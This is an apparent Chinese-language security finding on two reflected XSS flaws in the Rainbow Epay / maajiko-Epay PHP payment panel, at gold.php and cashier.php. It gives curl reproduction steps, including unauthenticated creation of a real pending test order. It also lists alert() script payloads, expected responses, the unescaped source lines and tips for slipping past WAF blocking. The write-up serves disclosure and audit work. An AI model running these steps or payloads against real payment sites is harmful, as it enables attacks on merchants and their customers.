# 彩虹易支付根级 gold.php / cashier.php 输出编码缺口（两处独立反射点）

## 一句话
易支付系 PHP 面板根目录的两个“从未被测绘”的入口文件对用户输入零 HTML 编码：
- `gold.php` 的 `out_trade_no` 在「订单号不存在」分支被原样拼进 `<p>`；
- `cashier.php` 的 `sitename`（base64 解码后）被原样拼进 `<title>` 与页脚 `<p>`。
零 Cookie、零登录即可触发，`<img src=x onerror=...>` 的标签与属性完整落地（仅闭合 `>` 被页面截断，服务端未做任何实体编码）。两页均无 CSP 响应头。

## 前置条件
1. 目标为彩虹易支付 / maajiko-Epay 系 PHP 支付面板（根目录直接可访问 `gold.php`、`cashier.php`、`submit2.php`、`user/test.php`）。
2. 零账号 / 零 Cookie / 零签名。
3. **必须直连**：`curl --noproxy '*'`（或 requests `trust_env=False`）。走平台/本机代理会改写响应体，是本类目标最常见的假阴性来源。
4. `cashier.php` 需要一个**真实存在**的 trade_no 才会渲染页面（否则走 sysmsg 提示页）；可用零鉴权测试单自建，见下 Step 0。

## Step 0：零鉴权造一个存在的 trade_no（cashier.php 用）
```bash
H='https://pay.<target>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
J=/tmp/cj.txt
# 取 csrf（页面通常带 captcha_open=0，无图形码）
curl -sk --noproxy '*' -A "$UA" -c $J "$H/user/test.php" -o t.html -w '%{http_code} %{size_download}\n'
CT=$(grep -o 'name="csrf_token" value="[^"]*"' t.html | head -1 | sed 's/.*value="//;s/"//')
# 建测试单
curl -sk --noproxy '*' -A "$UA" -b $J -c $J \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/test.php" -H "Origin: $H" \
  --data "money=1&typeid=1&csrf_token=$CT" "$H/user/ajax.php?act=testpay"
# 期望 {"code":0,"msg":"succ","url":"../submit2.php?typeid=1&trade_no=<TRADE_NO>"}
```
（测试单会真实落库为待支付态；只读页面，不付款、不改订单/配置。）

## A. gold.php — out_trade_no 未转义回显
```bash
# 主判据
curl -sk --noproxy '*' -A "$UA" -G --data-urlencode 'out_trade_no=<img src=x onerror=alert(1)>' \
  "$H/gold.php" -o g.html -w '%{http_code} %{size_download}\n'
grep -o 'out_trade_no=<img src=x onerror=alert(1)>' g.html   # 命中则原样落地
grep -c '&lt;' g.html                                        # 期望 0
```
实测基线（同版本对照，字节数会随版本浮动，只作趋势参考）：
| 请求 | 结果 |
|---|---|
| `?out_trade_no=<img src=x onerror=alert(1)>` | 200 / ≈2983B，正文 `<p>订单号不存在<br/>out_trade_no=<img src=x onerror=alert(1)></p>` |
| `?out_trade_no=zzz_none_8f3a2` | 200 / ≈2940B，纯文本回显（证明位置固定、只反射用户输入） |
| `?out_trade_no=`（空） | 200，「订单号不能为空」 |
| `?out_trade_no=<真实存在单号>` | 200，「支付成功」分支，**不回显**输入 |

→ 回显仅在「不存在订单号」分支，但该分支对任意匿名输入无条件进入。

## B. cashier.php — sitename(base64) 未转义注入 title + 页脚
```bash
SITENAME=$(printf '%s' '<img src=x onerror=alert(document.domain)>' | base64 -w0)
curl -sk --noproxy '*' -A "$UA" -G \
  --data-urlencode "trade_no=<TRADE_NO>" --data-urlencode "sitename=$SITENAME" \
  "$H/cashier.php" -o c.html -w '%{http_code} %{size_download}\n'
grep -nE '<title>|<img src=x onerror' c.html
```
实测（同版本对照）：
| 请求 | 结果 |
|---|---|
| `trade_no=<真实单>&sitename=base64(<img ... onerror=alert(document.domain)>)` | 200 / ≈2865B，`<title>收银台 \| <img src=x onerror=alert(document.domain) </title>` + 页脚 `<p> <img src=x onerror=alert(document.domain)</p>` |
| `sitename=base64(<script>alert(document.domain)</script>)` | 200 / ≈2859B，`<script>...</script` 原样落 title 与 footer |
| **不传 sitename**（阴性对照） | 200 / ≈2345B，`<title>收银台 \| <默认站名></title>`，无注入 |
| 传 sitename 但 trade_no 不存在 | 走 sysmsg「该订单号不存在」页，约 2345B 级 |

注意：响应里 `<img ...>` 的闭合 `>` 被模板截断，但 `<img`、`src=`、`onerror=` 全部原样保留 —— 判据是**服务端未做 HTML 实体编码**，不是浏览器是否弹窗。

## C. 上游源码对齐（判断“产品缺陷”还是“站点魔改”）
- `gold.php`（maajiko/Epay main）第 17–23 行：`$out_trade_no = $_GET['out_trade_no'];` … `$errmsg = '订单号不存在<br/>out_trade_no='.$out_trade_no;`，模板处 `<?php echo $errmsg?>` —— 无 `htmlspecialchars`。
- `cashier.php` 第 9–10 行：`$sitename=base64_decode(daddslashes($_GET['sitename']));`，第 29 行 `<?php echo $sitename?$sitename:$conf['sitename']?>` —— `daddslashes` 只处理引号/反斜杠，**不处理尖括号**。
- 站点文案/结构与上游逐字一致（「订单号不能为空」「订单号不存在<br/>out_trade_no=」「收银台 | 」），可确认同一实现。

## 判据（缺一不可）
1. 阳性：payload 的 `<img src=x onerror=...>` 在响应体中逐字出现；`&lt;` 计数为 0。
2. 良性对照：换成随机普通字符串，同位置回显同样内容（排除固定文案）。
3. 阴性对照：`cashier.php` 不传 `sitename` 必须回到默认站名、体积明显更小；`gold.php` 传真实存在单号必须走「支付成功」分支不回显。
4. 字节级留证：保存原始响应（`python repr` / `xxd`），不用肉眼判断。

## 常见失败原因（先排除再下结论）
1. **`cashier.php` 的 trade_no 不存在** → 走 sysmsg「该订单号不存在」提示页，根本进不到渲染分支。这是最大的假阴性来源，必须先自建测试单。
2. **没传 `sitename`** → 走 `$conf['sitename']` 默认值，天然无注入。
3. **`gold.php` 用了真实存在单号** → 命中「支付成功」分支，不回显输入；必须用不存在的单号。
4. **走了代理 / mitm** → 响应被改写或加壳。`--noproxy '*'` 直连。
5. **被 CF/WAF 拦** → 带浏览器 UA、串行间隔 ≥2s、不要并发；403/挑战页要换出口，而不是判阴性。
6. **目标模板已加 `htmlspecialchars`** → payload 变成 `&lt;img ...&gt;`，属已修复，直接放弃该点。
7. `gold.php` / `cashier.php` 404 → 非该产品线或入口已被移除，换 `/user/test.php`、`/submit2.php` 指认产品族后再试。

## 危害边界（不夸大）
- 仅**反射型**：需受害者点击构造好的 URL；无存储、无 CSRF token 参与、无需登录。
- `gold.php` 只回显 `out_trade_no`；`cashier.php` 需一个存在的 `trade_no`（可由公开的 `/pay/return/{trade_no}/` 页或订单号时间戳规律取得，不构成实质门槛）。
- 两页响应头均无 `Content-Security-Policy`，无框架层阻断。
- 本条判据止于「服务端未编码 + 标签属性原样落地」；未在真实浏览器验证弹窗，定级 medium。

## 同批顺带排除（避免重复投入）
- `gateway.php` POST `{"cmd":"qrcode","sn":"..."}` → 200/54B `{"cmd":"voice","msg":"设备关联的商户不存在"}`（零鉴权可达业务层，无数据回显）
- `api.php?s=merchant/info|merchant/orders|transfer/balance` → 200/41B `{"code":-4,"msg":"未传入任何参数"}`
- `cron.php?do=settle|order&key=` → 21B「监控密钥不正确」
- `wework.php` → 「签名验证失败」
- `index.php?mod/doc=nonexistent` → 23B「Template file not found」（源码层白名单 `^[a-zA-Z0-9_]+$` 前置）
- 上述均无 DB 连接串 / 商户 KEY / 管理员口令泄露。